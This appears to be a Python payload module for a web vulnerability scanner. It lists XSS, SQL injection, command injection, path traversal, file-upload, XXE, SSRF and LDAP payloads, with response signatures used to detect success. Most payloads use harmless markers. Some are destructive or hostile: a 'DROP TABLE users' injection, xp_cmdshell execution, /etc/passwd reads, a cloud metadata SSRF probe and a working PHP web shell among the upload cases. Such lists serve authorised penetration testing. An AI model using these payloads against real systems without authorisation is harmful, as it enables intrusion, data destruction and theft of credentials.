# ==================== XSS PAYLOADS ====================
# Marker string for XSS detection
XSS_TEST_MARKER = "AWSXSS2024TEST"

# Reflected XSS payloads (classic and modern) - Basic to Advanced
# Event handlers are tested FIRST as they bypass more filters than <script>
XSS_PAYLOADS = [
    # BASIC - Simple tags
    f'<script>{XSS_TEST_MARKER}</script>',
    f'<img src=x onerror={XSS_TEST_MARKER}>',
    f'<svg/onload={XSS_TEST_MARKER}>',
    f'<body onload={XSS_TEST_MARKER}>',
    f'<iframe src=javascript:{XSS_TEST_MARKER}>',
    
    # BASIC - Attribute breaking (most common in forms)
    f'"><script>{XSS_TEST_MARKER}</script>',
    f"'><script>{XSS_TEST_MARKER}</script>",
    f'"><img src=x onerror={XSS_TEST_MARKER}>',
    f"'><img src=x onerror={XSS_TEST_MARKER}>",
    f'" "><script>{XSS_TEST_MARKER}</script>',
    f"' '><script>{XSS_TEST_MARKER}</script>",
    
    # INTERMEDIATE - Event handlers variations
    f'<svg onload={XSS_TEST_MARKER}>',
    f'<marquee onstart={XSS_TEST_MARKER}>',
    f'<details open ontoggle={XSS_TEST_MARKER}>',
    f'<input onfocus={XSS_TEST_MARKER} autofocus>',
    f'<select onfocus={XSS_TEST_MARKER} autofocus>',
    f'<textarea onfocus={XSS_TEST_MARKER} autofocus>',
    f'<keygen onfocus={XSS_TEST_MARKER} autofocus>',
    f'<video><source onerror={XSS_TEST_MARKER}>',
    f'<audio src=x onerror={XSS_TEST_MARKER}>',
    
    # INTERMEDIATE - Context breaking
    f'/"><script>{XSS_TEST_MARKER}</script>',
    f'/><script>{XSS_TEST_MARKER}</script>',
    f"</script><script>{XSS_TEST_MARKER}</script>",
    f'</title><script>{XSS_TEST_MARKER}</script>',
    f'</textarea><script>{XSS_TEST_MARKER}</script>',
    
    # INTERMEDIATE - HTML5 tags
    f'<svg><script>{XSS_TEST_MARKER}</script></svg>',
    f'<math><script>{XSS_TEST_MARKER}</script></math>',
    f'<embed src=javascript:{XSS_TEST_MARKER}>',
    f'<object data=javascript:{XSS_TEST_MARKER}>',
    
    # ADVANCED - JavaScript protocol variations
    f'<a href=javascript:{XSS_TEST_MARKER}>click</a>',
    f'<form action=javascript:{XSS_TEST_MARKER}><input type=submit>',
    f'javascript:{XSS_TEST_MARKER}',
    f'jAvAsCrIpT:{XSS_TEST_MARKER}',
    f'JaVaScRiPt:{XSS_TEST_MARKER}',
    f'&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;{XSS_TEST_MARKER}',
    
    # ADVANCED - Encoding bypasses
    f'%3Cscript%3E{XSS_TEST_MARKER}%3C/script%3E',
    f'&lt;script&gt;{XSS_TEST_MARKER}&lt;/script&gt;',
    f'\\x3cscript\\x3e{XSS_TEST_MARKER}\\x3c/script\\x3e',
    f'\\u003cscript\\u003e{XSS_TEST_MARKER}\\u003c/script\\u003e',
    
    # ADVANCED - Filter evasion
    f'<scr<script>ipt>{XSS_TEST_MARKER}</scr</script>ipt>',
    f'<<SCRIPT>{XSS_TEST_MARKER}//<</SCRIPT>',
    f'<IMG """><SCRIPT>{XSS_TEST_MARKER}</SCRIPT>">',
    f'<script><!--{XSS_TEST_MARKER}//--></script>',
    f'<script>/*{XSS_TEST_MARKER}*/</script>',
    
    # ADVANCED - DOM-based patterns
    f'"><a onmouseover={XSS_TEST_MARKER}>XSS</a>',
    f'"><div style="background:url(javascript:{XSS_TEST_MARKER})">',
    f'<table background=javascript:{XSS_TEST_MARKER}>',
    
    # HARD - Polyglot and exotic
    f"'-{XSS_TEST_MARKER}-'",
    f'";{XSS_TEST_MARKER};"',
    f'<style>@import"javascript:{XSS_TEST_MARKER}";</style>',
    f'<link rel=stylesheet href=javascript:{XSS_TEST_MARKER}>',
    f'<base href=javascript:{XSS_TEST_MARKER}//>'
]

# Path-based XSS payloads (for testing in URL path like /page.php/PAYLOAD)
XSS_PATH_PAYLOADS = [
    f'/"><script>{XSS_TEST_MARKER}</script>',
    f'/"><img src=x onerror={XSS_TEST_MARKER}>',
    f'/">javascript:confirm({XSS_TEST_MARKER})',
    f'/" "><script>{XSS_TEST_MARKER}</script>',
    f"/'><script>{XSS_TEST_MARKER}</script>",
    f'/"><svg/onload={XSS_TEST_MARKER}>',
    f'/" onload={XSS_TEST_MARKER} "',
    f'/"><a href=javascript:{XSS_TEST_MARKER}>click</a>',
    f'/"><iframe src=javascript:{XSS_TEST_MARKER}>',
    f'/"><body onload={XSS_TEST_MARKER}>',
]

# ==================== SQL INJECTION PAYLOADS ====================

# Error-based SQLi payloads
SQLI_ERROR_PAYLOADS = [
    # Single and double quotes (basic detection)
    "'",
    '"',
    "\\",
    "`",
    
    # Boolean-based (most reliable for exploitation)
    "' OR '1'='1",
    "' OR 1=1--",
    "' OR 1=1#",
    "' OR 1=1/*",
    '" OR "1"="1',
    '" OR 1=1--',
    "OR 1=1--",
    "OR '1'='1",
    
    # Numeric injection (no quotes needed)
    "1 OR 1=1",
    "1' OR '1'='1",
    "1) OR ('1'='1",
    "1')) OR (('1'='1",
    
    # Authentication bypass variants
    "admin' OR '1'='1",
    "admin' OR 1=1--",
    "admin'--",
    "admin' #",
    "admin'/*",
    "') OR ('1'='1",
    "') OR '1'='1'--",
    
    # Different comment styles
    "' OR '1'='1' --",
    "' OR '1'='1' #",
    "' OR '1'='1'/*",
    "' OR '1'='1';--",
    
    # UNION-based (data extraction)
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL--",
    "' UNION SELECT 1,2,3--",
    "' UNION SELECT 1,2,3,4--",
    "' UNION SELECT 1,2,3,4,5--",
    "' UNION ALL SELECT NULL--",
    
    # Blind SQL injection tests
    "' AND '1'='1",
    "' AND '1'='2",
    "' AND 1=1--",
    "' AND 1=2--",
    
    # Stacked queries
    "'; DROP TABLE users--",
    "'; EXEC xp_cmdshell('dir')--",
    "'; WAITFOR DELAY '00:00:05'--",
    
    # Parenthesis manipulation
    "))",
    "((",
    "'))",
    "')('",
    "')) OR (('1'='1",
    
    # MySQL specific
    "' OR '1'='1' LIMIT 1--",
    "' ORDER BY 1--",
    "' ORDER BY 10--",
    "' GROUP BY 1--",
    
    # Advanced patterns
    "1' AND '1'='1",
    "1' AND '1'='2",
    "1 AND 1=1",
    "1 AND 1=2",
]

# Time-based blind SQLi payloads
SQLI_TIME_BASED_PAYLOADS = [
    # MySQL
    "' OR SLEEP(5)--",
    "' AND SLEEP(5)--",
    "1' AND SLEEP(5)--",
    "' OR IF(1=1,SLEEP(5),0)--",
    
    # PostgreSQL
    "' OR pg_sleep(5)--",
    "'; SELECT pg_sleep(5)--",
    
    # Microsoft SQL Server
    "' WAITFOR DELAY '0:0:5'--",
    "'; WAITFOR DELAY '0:0:5'--",
    "1'; WAITFOR DELAY '0:0:5'--",
    
    # Oracle
    "' AND DBMS_LOCK.SLEEP(5)--",
    "' OR DBMS_LOCK.SLEEP(5)--",
    
    # SQLite
    "' AND (SELECT CASE WHEN (1=1) THEN (SELECT 1 FROM (SELECT RANDOMBLOB(500000000)) WHERE 1) ELSE 0 END)--",
]

# UNION-based SQLi payloads for data extraction (payload, expected_marker)
SQLI_UNION_PAYLOADS = [
    # Single column tests with unique marker
    ("' UNION SELECT '31337'--", "31337"),
    ("' UNION SELECT '31337','31337'--", "31337"),
    ("' UNION SELECT '31337','31337','31337'--", "31337"),
    ("' UNION SELECT 31337--", "31337"),
    ("' UNION SELECT 31337,31337--", "31337"),
    ("' UNION SELECT 31337,31337,31337--", "31337"),
    ("' UNION SELECT 31337,31337,31337,31337--", "31337"),
    ("' UNION SELECT 31337,31337,31337,31337,31337--", "31337"),
    
    # Database enumeration
    ("' UNION SELECT database()--", "database"),
    ("' UNION SELECT user()--", "user"),
    ("' UNION SELECT version()--", None),
    ("' UNION SELECT @@version--", None),
    ("' UNION SELECT schema_name FROM information_schema.schemata LIMIT 1--", None),
    
    # Table enumeration
    ("' UNION SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 1--", None),
    ("' UNION SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()--", None),
    
    # Column enumeration
    ("' UNION SELECT column_name FROM information_schema.columns WHERE table_schema=database() LIMIT 1--", None),
    ("' UNION SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_schema=database()--", None),
]

# Boolean-based blind SQLi payloads
SQLI_BOOLEAN_PAYLOADS = [
    ("' AND '1'='1", "' AND '1'='2"),  # True/False pair
    ("' OR '1'='1' --", "' OR '1'='2' --"),
    ("1' AND 1=1--", "1' AND 1=2--"),
]

# ==================== SQL ERROR SIGNATURES ====================
SQLI_ERROR_SIGNATURES = [
    # MySQL
    'you have an error in your sql syntax',
    'warning: mysql',
    'mysql_fetch',
    'mysql_num_rows',
    'mysql error',
    'supplied argument is not a valid mysql',
    
    # PostgreSQL
    'postgresql',
    'pg_query',
    'pg_exec',
    'unterminated quoted string',
    
    # Microsoft SQL Server
    'microsoft sql server',
    'odbc sql server driver',
    'sql server',
    'unclosed quotation mark',
    'incorrect syntax near',
    
    # Oracle
    'oracle error',
    'ora-',
    'oracle.jdbc',
    'quoted string not properly terminated',
    
    # Generic
    'sql syntax',
    'database error',
    'syntax error',
    'unexpected end of sql command',
    'warning: odbc',
    'microsoft jet database engine',
    'exception occurred',
    'invalid query',
    'sqlite',
    'sqlstate',
]

# ==================== COMMAND INJECTION PAYLOADS ====================
COMMAND_INJECTION_PAYLOADS = [
    # Unix/Linux
    "; ls",
    "| ls",
    "; cat /etc/passwd",
    "| cat /etc/passwd",
    "; id",
    "; whoami",
    "$(whoami)",
    "`whoami`",
    "&& whoami",
    "|| whoami",
    
    # Windows
    "& dir",
    "| dir",
    "; dir",
    "& type C:\\Windows\\win.ini",
    
    # Time-based detection
    "; sleep 5",
    "| sleep 5",
    "; ping -c 5 127.0.0.1",
    "& ping -n 5 127.0.0.1",
]

COMMAND_INJECTION_SIGNATURES = [
    'root:',  # /etc/passwd content
    'bin/bash',
    'uid=',
    'gid=',
    'windows',  # Windows directory listings
    'system32',
    'volume in drive',
]

# ==================== PATH TRAVERSAL PAYLOADS ====================
PATH_TRAVERSAL_PAYLOADS = [
    # Basic traversal
    "../../../etc/passwd",
    "..\\..\\..\\windows\\win.ini",
    
    # Encoded variants
    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "..%2F..%2F..%2Fetc%2Fpasswd",
    
    # Double encoding
    "%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd",
    
    # NULL byte injection
    "../../../etc/passwd%00",
    "..\\..\\..\\windows\\win.ini%00",
    
    # Absolute paths
    "/etc/passwd",
    "C:\\windows\\win.ini",
]

PATH_TRAVERSAL_SIGNATURES = [
    'root:',
    'for 16-bit app support',
    '[fonts]',
    '[extensions]',
]

# ==================== FILE UPLOAD PAYLOADS ====================
# Test file types for upload vulnerability testing
FILE_UPLOAD_TEST_CASES = [
    # Category 1: Server-side scripts (CRITICAL)
    {
        'filename': 'shell.php',
        'content': '<?php echo "AWS_UPLOAD_TEST"; system($_GET["cmd"]); ?>',
        'content_type': 'application/x-php',
        'category': 'PHP Script',
        'risk': 'CRITICAL',
        'exploit': 'Remote Code Execution (RCE)'
    },
    {
        'filename': 'backdoor.jsp',
        'content': '<% out.println("AWS_UPLOAD_TEST"); %>',
        'content_type': 'application/jsp',
        'category': 'JSP Script',
        'risk': 'CRITICAL',
        'exploit': 'Remote Code Execution (RCE)'
    },
    {
        'filename': 'webshell.asp',
        'content': '<% Response.Write("AWS_UPLOAD_TEST") %>',
        'content_type': 'application/asp',
        'category': 'ASP Script',
        'risk': 'CRITICAL',
        'exploit': 'Remote Code Execution (RCE)'
    },
    {
        'filename': 'exploit.py',
        'content': 'print("AWS_UPLOAD_TEST")',
        'content_type': 'text/x-python',
        'category': 'Python Script',
        'risk': 'CRITICAL',
        'exploit': 'Remote Code Execution (RCE)'
    },
    
    # Category 2: Double extensions (CRITICAL BYPASS)
    {
        'filename': 'image.jpg.php',
        'content': '<?php echo "AWS_UPLOAD_TEST"; ?>',
        'content_type': 'image/jpeg',
        'category': 'Double Extension PHP',
        'risk': 'CRITICAL',
        'exploit': 'Extension validation bypass -> RCE'
    },
    {
        'filename': 'document.pdf.jsp',
        'content': '<% out.println("AWS_UPLOAD_TEST"); %>',
        'content_type': 'application/pdf',
        'category': 'Double Extension JSP',
        'risk': 'CRITICAL',
        'exploit': 'Extension validation bypass -> RCE'
    },
    {
        'filename': 'photo.png.asp',
        'content': '<% Response.Write("AWS_UPLOAD_TEST") %>',
        'content_type': 'image/png',
        'category': 'Double Extension ASP',
        'risk': 'CRITICAL',
        'exploit': 'Extension validation bypass -> RCE'
    },
    
    # Category 3: Case sensitivity bypass (CRITICAL)
    {
        'filename': 'script.PHP',
        'content': '<?php echo "AWS_UPLOAD_TEST"; ?>',
        'content_type': 'application/x-php',
        'category': 'Case Bypass (PHP)',
        'risk': 'CRITICAL',
        'exploit': 'Case-sensitive filter bypass -> RCE'
    },
    {
        'filename': 'webshell.PhP',
        'content': '<?php echo "AWS_UPLOAD_TEST"; ?>',
        'content_type': 'application/x-php',
        'category': 'Case Bypass (PhP)',
        'risk': 'CRITICAL',
        'exploit': 'Mixed-case filter bypass -> RCE'
    },
    
    # Category 4: Executable files (HIGH)
    {
        'filename': 'virus.bat',
        'content': '@echo AWS_UPLOAD_TEST',
        'content_type': 'application/bat',
        'category': 'Windows Batch',
        'risk': 'HIGH',
        'exploit': 'Malware distribution'
    },
    {
        'filename': 'trojan.sh',
        'content': '#!/bin/bash\necho "AWS_UPLOAD_TEST"',
        'content_type': 'application/x-sh',
        'category': 'Shell Script',
        'risk': 'HIGH',
        'exploit': 'Malware distribution'
    },
    
    # Category 5: Markup/Script files (MEDIUM-HIGH)
    {
        'filename': 'phishing.html',
        'content': f'<html><body><script>{XSS_TEST_MARKER}</script><p>AWS_UPLOAD_TEST</p></body></html>',
        'content_type': 'text/html',
        'category': 'HTML with Script',
        'risk': 'MEDIUM',
        'exploit': 'Stored XSS / Phishing'
    },
    {
        'filename': 'xss_payload.svg',
        'content': f'<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><text>AWS_UPLOAD_TEST</text></svg>',
        'content_type': 'image/svg+xml',
        'category': 'SVG with Script',
        'risk': 'MEDIUM',
        'exploit': 'Stored XSS via SVG'
    },
    {
        'filename': 'data.xml',
        'content': '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;AWS_UPLOAD_TEST</root>',
        'content_type': 'text/xml',
        'category': 'XML with XXE',
        'risk': 'MEDIUM',
        'exploit': 'XXE / Data exfiltration'
    },
    
    # Category 6: Safe control (for baseline)
    {
        'filename': 'test.txt',
        'content': 'AWS_UPLOAD_TEST - Plain text file',
        'content_type': 'text/plain',
        'category': 'Safe Text File',
        'risk': 'LOW',
        'exploit': 'None (baseline test)'
    },
]

# ==================== HEADER FUZZING ====================
# Common header injection payloads
HEADER_INJECTION_PAYLOADS = [
    "\r\nX-Injected: true",
    "\nX-Injected: true",
    "%0d%0aX-Injected: true",
]

# ==================== XXE PAYLOADS ====================
XXE_PAYLOADS = [
    '''<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>''',
    
    '''<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>
<foo>&xxe;</foo>''',
]

# ==================== SSRF PAYLOADS ====================
SSRF_PAYLOADS = [
    "http://localhost",
    "http://127.0.0.1",
    "http://127.0.0.1:80",
    "http://127.0.0.1:22",
    "http://169.254.169.254/latest/meta-data/",  # AWS metadata
    "file:///etc/passwd",
]

# ==================== LDAP INJECTION PAYLOADS ====================
LDAP_INJECTION_PAYLOADS = [
    "*",
    "*)(&",
    "*)(|(&",
    "admin)(&",
    "*)(|(cn=*",
]

# ==================== PAYLOAD HELPERS ====================
def get_payloads_by_type(vuln_type):
    """Get payloads for a specific vulnerability type"""
    payload_map = {
        'xss': XSS_PAYLOADS,
        'sqli_error': SQLI_ERROR_PAYLOADS,
        'sqli_time': SQLI_TIME_BASED_PAYLOADS,
        'sqli_boolean': SQLI_BOOLEAN_PAYLOADS,
        'command_injection': COMMAND_INJECTION_PAYLOADS,
        'path_traversal': PATH_TRAVERSAL_PAYLOADS,
        'file_upload': FILE_UPLOAD_TEST_CASES,
    }
    return payload_map.get(vuln_type, [])

def get_signatures_by_type(vuln_type):
    """Get detection signatures for a specific vulnerability type"""
    signature_map = {
        'sqli': SQLI_ERROR_SIGNATURES,
        'command_injection': COMMAND_INJECTION_SIGNATURES,
        'path_traversal': PATH_TRAVERSAL_SIGNATURES,
    }
    return signature_map.get(vuln_type, [])
